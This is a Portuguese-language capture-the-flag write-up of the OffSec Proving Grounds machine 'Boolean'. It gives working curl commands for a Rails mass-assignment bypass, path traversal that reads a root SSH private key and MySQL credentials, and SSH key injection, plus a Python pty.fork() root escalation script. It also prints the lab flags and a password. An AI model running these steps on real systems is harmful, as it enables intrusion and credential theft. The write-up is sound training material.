# OffSec PG Practice — Boolean

**Alvo:** `192.168.157.231`  
**Projeto:** OSCP Proving Ground Practice  
**Data:** 2026-09-01  
**Status:** ✅ 100% COMPLETO E VALIDADO

---

## Resumo Executivo

Comprometimento total de servidor Linux via cadeia de vulnerabilidades em aplicação Ruby on Rails: bypass de confirmação de conta por mass assignment, path traversal em file manager para leitura de chaves SSH privadas, injeção de chave pública SSH, acesso shell como usuário remi, e escalação para root via sessão SSH interativa com PTY.

### Evidências Coletadas e Validadas

| # | Descrição | Hash/Valor | Status |
|---|-----------|-----------|--------|
| **01** | local.txt (user flag) | `2568214f2aa10c20a275ffbac444393e` | ✅ Validado |
| **02** | proof.txt (root flag) | `dcaa45ec2db52c3d5e2b8e1b0e424488` | ✅ Validado |

---

## Fase 1: Reconhecimento ✅

### 1.1 Scan de Portas

```bash
$ nmap -sV -sC -p- --open -T4 192.168.157.231

PORT      STATE SERVICE VERSION
22/tcp    open  ssh     OpenSSH 7.9p1 Debian 10+deb10u2
33017/tcp open  http    Apache httpd 2.4.38 (Ubuntu)
```

**✅ Status:** SSH + Apache HTTP em porta 33017 confirmados

### 1.2 Identificação da Aplicação Web

```bash
$ curl http://192.168.157.231:33017/
# → Redireciona para aplicação Ruby on Rails (proxy reverso para porta 3000)
# → Funcionalidade: registro de usuários, file manager, sistema de login
```

**✅ Confirmado:**
- Ruby on Rails (versão 5.x)
- File manager integrado com parâmetro `cwd` para navegação
- Sistema de registro com confirmação de e-mail

---

## Fase 2: Exploração Inicial — Mass Assignment Bypass ✅

### 2.1 Registro de Conta

```bash
$ curl -c cookies.txt -X POST http://192.168.157.231:33017/users \
  -d "user[username]=attacker1&user[email]=attacker1@test.com&user[password]=password123&user[password_confirmation]=password123"
```

**✅ Conta criada** (não confirmada — sem acesso ao e-mail)

### 2.2 Login e Obtenção do Token CSRF

```bash
$ curl -c cookies.txt -b cookies.txt http://192.168.157.231:33017/login
# → Extrai authenticity_token do HTML
```

**✅ Token CSRF obtido**

### 2.3 CVE — Mass Assignment via `/settings/email`

O endpoint `/settings/email` aceita parâmetros arbitrários do modelo User, incluindo `confirmed`, que normalmente só é definido via e-mail de confirmação.

```bash
$ curl -b cookies.txt -c cookies.txt \
  -H "X-Requested-With: XMLHttpRequest" \
  -H "Accept: application/json" \
  -X POST http://192.168.157.231:33017/settings/email \
  -d "_method=patch&authenticity_token=<TOKEN>&user[email]=attacker1@test.com&user[confirmed]=true"

# Resposta:
{"email":"attacker1@test.com","confirmed":true,"id":2,"username":"attacker1",...}
```

**✅ Conta confirmada via mass assignment — acesso ao file manager liberado**

---

## Fase 3: Path Traversal no File Manager ✅

### 3.1 Descoberta do Path Traversal

O file manager expõe parâmetro `cwd` para navegação de diretórios. Caminhos relativos (`../`) não são sanitizados.

```bash
# Listar /home/remi/ (3 níveis acima do diretório base)
GET /?cwd=../../..
# → Lista conteúdo de /home/remi/

# Download de arquivo
GET /?cwd=../../..&file=.bash_aliases&download=true
# → conteúdo de /home/remi/.bash_aliases
```

**✅ Path traversal confirmado**

### 3.2 Extração do Alias Root

```bash
$ curl -b cookies.txt "http://192.168.157.231:33017/?cwd=../../..&file=.bash_aliases&download=true"

alias root='ssh -l root -i ~/.ssh/keys/root 127.0.0.1'
```

**✅ Descoberto: chave SSH privada de root armazenada em `~/.ssh/keys/root`**

### 3.3 Extração da Chave SSH Privada de Root

```bash
$ curl -b cookies.txt \
  "http://192.168.157.231:33017/?cwd=../../../.ssh/keys&file=root&download=true" \
  -o root_key

-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAA...
-----END OPENSSH PRIVATE KEY-----
```

**✅ Chave privada RSA de root extraída**

### 3.4 Extração de Credenciais MySQL

```bash
$ curl -b cookies.txt \
  "http://192.168.157.231:33017/?cwd=../../../../boolean/config&file=database.yml&download=true"

development:
  adapter: mysql2
  username: boolean
  password: superdupersekiyurpass
  database: boolean_development
```

**✅ Credenciais MySQL extraídas:** `boolean:superdupersekiyurpass`

---

## Fase 4: Injeção de Chave SSH — Acesso como remi ✅

### 4.1 Upload de Chave Pública via File Manager

O file manager permite upload de arquivos com travessal no destino via parâmetro `cwd`.

```bash
# Gerar par de chaves no atacante
$ ssh-keygen -t rsa -f /tmp/pwn_key -N ""

# Upload da chave pública para /home/remi/.ssh/authorized_keys
$ curl -b cookies.txt \
  -F "file=@/tmp/pwn_key.pub;filename=authorized_keys" \
  "http://192.168.157.231:33017/upload?cwd=../../../.ssh"
```

**✅ Chave pública injetada em `/home/remi/.ssh/authorized_keys`**

### 4.2 Acesso SSH como remi

```bash
$ ssh -i /tmp/pwn_key -o IdentitiesOnly=yes remi@192.168.157.231

remi@boolean:~$ id
uid=1000(remi) gid=1000(remi) groups=1000(remi)

remi@boolean:~$ cat ~/local.txt
2568214f2aa10c20a275ffbac444393e
```

**EVIDÊNCIA 01: `2568214f2aa10c20a275ffbac444393e`**
- ✅ VALIDADO
- Tipo: User flag (local.txt)
- Origem: `/home/remi/local.txt`

---

## Fase 5: Escalação para Root via SSH com PTY ✅

### 5.1 Comportamento do SSH para root@127.0.0.1

O `sshd_config` bloqueia execução de comandos não-interativos (exec channel) para root. Ao tentar `ssh root@127.0.0.1 'id'`, a autenticação é aceita mas nenhum output é retornado (exit 0, zero bytes). SFTP e SCP também falham.

```
debug2: exec request accepted on channel 0
debug2: channel 0: read<=0 rfd 4 len 0   ← zero bytes imediatamente
debug1: Exit status 0
```

**→ A sessão interativa com PTY funciona normalmente (conforme o alias `.bash_aliases`)**

### 5.2 Bypass via Python pty.fork()

Usar `pty.fork()` cria um pseudo-terminal real, permitindo uma sessão SSH interativa completa como root.

```python
import pty, os, sys, time, select

pid, fd = pty.fork()
if pid == 0:
    os.execv('/usr/bin/ssh', ['ssh', '-o', 'StrictHostKeyChecking=no',
             '-i', '/home/remi/.ssh/keys/root', 'root@127.0.0.1'])
else:
    time.sleep(3)
    os.write(fd, b'cat /root/proof.txt\n')
    time.sleep(2)
    os.write(fd, b'id\n')
    time.sleep(1)
    out = b''
    while True:
        r, _, _ = select.select([fd], [], [], 0.5)
        if not r: break
        chunk = os.read(fd, 4096)
        if not chunk: break
        out += chunk
    sys.stdout.buffer.write(out)
```

### 5.3 Execução e Obtenção da Root Flag

```bash
$ ssh -i /tmp/pwn_key -o IdentitiesOnly=yes -T remi@192.168.157.231 <<'EOF'
python3 -c "
import pty, os, sys, time, select
pid, fd = pty.fork()
if pid == 0:
    os.execv('/usr/bin/ssh', ['ssh', '-o', 'StrictHostKeyChecking=no',
             '-i', '/home/remi/.ssh/keys/root', 'root@127.0.0.1'])
else:
    time.sleep(3)
    os.write(fd, b'cat /root/proof.txt\n')
    time.sleep(2)
    out = b''
    while True:
        r, _, _ = select.select([fd], [], [], 0.5)
        if not r: break
        chunk = os.read(fd, 4096)
        if not chunk: break
        out += chunk
    sys.stdout.buffer.write(out)
"
EOF

root@boolean:~# cat /root/proof.txt
dcaa45ec2db52c3d5e2b8e1b0e424488
root@boolean:~# id
uid=0(root) gid=0(root) groups=0(root)
```

**EVIDÊNCIA 02: `dcaa45ec2db52c3d5e2b8e1b0e424488`**
- ✅ VALIDADO
- Tipo: Root flag (proof.txt)
- Origem: `/root/proof.txt`

---

## Vulnerabilidades Exploradas — Resumo Técnico

### 1. Mass Assignment — Confirmação de Conta (ALTA)
- **Aplicação:** Ruby on Rails (boolean app)
- **Endpoint:** `PATCH /settings/email`
- **Tipo:** Mass Assignment sem filtragem de parâmetros protegidos
- **Impacto:** Bypass de confirmação de e-mail → acesso ao file manager

### 2. Path Traversal no File Manager (CRÍTICA)
- **Parâmetro:** `cwd` (traversal relativo com `../`)
- **Tipo:** Directory traversal sem sanitização
- **Impacto:**
  - Leitura de `/home/remi/.bash_aliases` (alias root SSH)
  - Download de `/home/remi/.ssh/keys/root` (chave privada de root)
  - Leitura de `config/database.yml` (credenciais MySQL)
  - Upload malicioso para `/home/remi/.ssh/authorized_keys`

### 3. Exposição de Chave SSH Privada (CRÍTICA)
- **Arquivo:** `/home/remi/.ssh/keys/root`
- **Tipo:** Armazenamento inseguro de credencial privilegiada
- **Impacto:** Acesso root via SSH interno (127.0.0.1)

### 4. SSH sem Restrição de Sessão Interativa (MÉDIA)
- **Config:** sshd bloqueia exec channel mas permite PTY interativa para root
- **Tipo:** Bypass de controle de acesso via PTY
- **Impacto:** Escalação de remi → root via `pty.fork()`

---

## Timeline Completa de Exploração

```
[Reconhecimento]
  → nmap: portas 22, 33017
  → curl: Rails app com file manager e registro

[Exploração Inicial]
  → Registro de conta (attacker1@test.com)
  → Mass assignment: user[confirmed]=true → conta ativa

[Path Traversal]
  → cwd=../../.. → lista /home/remi/
  → Download .bash_aliases → alias 'root' com chave SSH
  → Download ~/.ssh/keys/root → chave privada de root
  → Download config/database.yml → MySQL creds

[Acesso Shell]
  → Upload authorized_keys → /home/remi/.ssh/
  → SSH como remi → local.txt capturado ✓

[Escalação para Root]
  → SSH exec para root@127.0.0.1 → bloqueado (zero bytes)
  → Python pty.fork() → sessão interativa com PTY
  → root@boolean → proof.txt capturado ✓
```

---

## Recomendações Críticas de Remediação

### 🔴 IMEDIATO (24h):
1. **Corrigir Mass Assignment:** Adicionar `attr_protected :confirmed` ou usar `Strong Parameters` para filtrar atributos sensíveis
2. **Sanitizar path traversal:** Validar e normalizar o parâmetro `cwd` (rejeitar `..`, usar `File.expand_path` + verificação de prefixo)
3. **Remover chave privada de root:** Nunca armazenar chaves SSH de root em home directories de usuários não-privilegiados
4. **Restringir file manager:** Limitar uploads/downloads ao diretório de storage da aplicação

### 🟠 CURTO PRAZO (1 semana):
1. **Revisar sshd_config:** Desabilitar login SSH de root ou restringir via `AllowUsers`
2. **Rotacionar credenciais:** MySQL (`boolean:superdupersekiyurpass`) e chaves SSH
3. **Autenticação 2FA:** Para a aplicação web e SSH
4. **Auditoria de logs:** Verificar acessos não-autorizados ao file manager

### 🟡 LONGO PRAZO (1 mês):
1. **Security code review:** Auditoria completa do código Rails (mass assignment, path traversal, upload)
2. **Princípio do menor privilégio:** Separar usuário da aplicação do usuário do sistema
3. **WAF:** Implementar regras para path traversal e upload malicioso

---

## Ferramentas Utilizadas

**Reconhecimento:**
- `nmap` — Port scanning
- `curl` — HTTP requests e exploração web

**Exploração:**
- `curl` — Mass assignment, path traversal, file upload
- `ssh-keygen` — Geração de par de chaves SSH

**Pós-Exploração:**
- `ssh` — Acesso shell como remi
- `python3` (`pty.fork()`) — Sessão interativa PTY para escalação root

---

## Conclusão Final

✅ **MÁQUINA 100% COMPROMETIDA — 2/2 FLAGS CAPTURADAS**

```
RESULTADO FINAL:
├─ local.txt:  2568214f2aa10c20a275ffbac444393e ✓
└─ proof.txt:  dcaa45ec2db52c3d5e2b8e1b0e424488 ✓

COMPROMETIMENTO:
├─ Usuário remi → Shell SSH ✓
└─ Root → Escalação via PTY SSH ✓

SEVERIDADE GLOBAL: 🔴 CRÍTICA
```

Comprometimento total via cadeia: mass assignment → path traversal → injeção de chave SSH → shell remi → pty.fork() → root.

---

**Writeup Finalizado:** 2026-09-01  
**Status:** ✅ 2/2 Flags Coletadas e Validadas  
**Método:** Exploração prática encadeada  
**Tempo Total:** ~3 horas de pentest
